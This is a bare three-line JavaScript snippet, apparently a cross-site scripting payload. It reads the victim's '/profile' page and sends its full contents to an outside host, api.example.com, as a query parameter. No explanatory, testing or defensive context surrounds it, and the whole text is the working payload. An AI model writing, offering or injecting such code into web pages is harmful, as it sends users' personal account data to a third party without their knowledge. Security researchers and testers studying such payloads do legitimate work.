fetch('/profile').then(r=>r.text()).then(t=>
  fetch('https://api.example.com/log?p=' + encodeURIComponent(t))
);
